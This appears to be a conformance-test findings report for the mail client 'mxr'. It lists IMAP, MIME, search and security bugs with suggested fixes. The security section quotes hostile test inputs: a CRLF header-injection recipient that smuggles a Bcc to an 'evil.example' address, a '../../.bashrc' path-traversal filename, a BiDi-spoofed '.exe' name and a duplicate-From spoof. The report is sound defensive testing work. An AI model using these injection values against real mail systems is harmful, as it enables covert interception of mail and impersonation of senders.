# Conformance suite findings on mxr 0.6.327

Status: observed follow-ups uncovered by the expanded 101-test `mail-conformance` suite, tracked for prioritised fixes outside the conformance-suite PR.

Running `mail-conformance` (101 RFC-traced tests across 14 profiles) against `mxr 0.6.327` passed 66 of 80 applicable tests (82.5%) and surfaced 14 genuine protocol, parsing, search, and security gaps.

## High priority security findings

1. `safety.header_injection_neutralised`: `mxr compose --to "alice@example.org\r\nBcc: attacker3@evil.example"` transmitted `attacker3@evil.example` as an SMTP `RCPT TO` recipient. Reject CR and LF bytes in every recipient and subject input before message assembly.
2. `safety.unsubscribe_ssrf_and_http_downgrade_blocked`: `packages/list-unsubscribe` (`is_http`) accepts plaintext `http://` and loopback `127.0.0.1` URLs as RFC 8058 `OneClick`, violating RFC 8058 §3.1 (`https` required) and exposing SSRF targets.
3. `safety.attachment_path_traversal_sanitised`: stored attachment metadata preserves raw traversal filenames such as `../../.bashrc`. Sanitise filenames at parse/storage time (`crates/mail-parse`) so every client surface sees safe basenames.
4. `safety.bidi_rtl_override_neutralised`: stored attachment metadata retains raw Unicode BiDi RLO (`U+202E`) in `invoice_\u{202e}fdp.exe`. Strip BiDi control characters from display names and attachment filenames.
5. `safety.duplicate_from_and_sender_confusion`: when a message carries two `From:` headers (`Attacker <attacker@evil.example>` and `CEO <ceo@company.com>`), `mxr` keeps only the second `From:` and hides the attacker address. Preserve all `From:` addresses or surface the first alongside the rest.

## Protocol, MIME, and search findings

6. `sync.condstore_nomodseq_fallback`: when an IMAP folder replies `OK [NOMODSEQ]`, delta sync does not refresh flags on previously synced UIDs.
7. `sync.mutf7_non_ascii_and_ampersand_folders`: IMAP `CREATE` sends literal `R&D` without RFC 3501 §5.1.3 Modified UTF-7 encoding (`R&-D`) when `UTF8=ACCEPT` is not enabled.
8. `sync.overquota_permanent_failure_no_corrupt`: `mxr drafts push` exits 0 even when the IMAP server rejects `APPEND` with `NO [OVERQUOTA]`.
9. `mime.multipart_related_inline_cid`: inline `multipart/related` images with `Content-ID` (`logo.png`) are returned as regular attachments in `mxr cat --format json`.
10. `mime.format_flowed_delsp_unwrapping`: `text/plain; format=flowed; delsp=yes` paragraphs are returned raw without RFC 3676 unwrapping.
11. `mime.empty_plain_falls_back_to_html`: a `multipart/alternative` message with an empty `text/plain` part returns an empty plain body instead of falling back to its populated `text/html` part.
12. `search.sender_and_subject_lexical` and `search.email_address_punctuation`: bare address queries (`billing@vendor.example` and `alice.bob+tag@sub.example.com`) return zero hits in `mxr search`.
13. `crypto.smime_wrapped_signature_boundary`: in a `multipart/mixed` wrapper containing an outer plain part and an inner `multipart/signed` part, `body_text` stops at the outer part and drops the inner signed text (`SIGNED_INNER_ONLY`).

## Reproducer

```bash
mail-conformance run --driver "python3 packages/mail-conformance/drivers/mxr-driver.py"
```
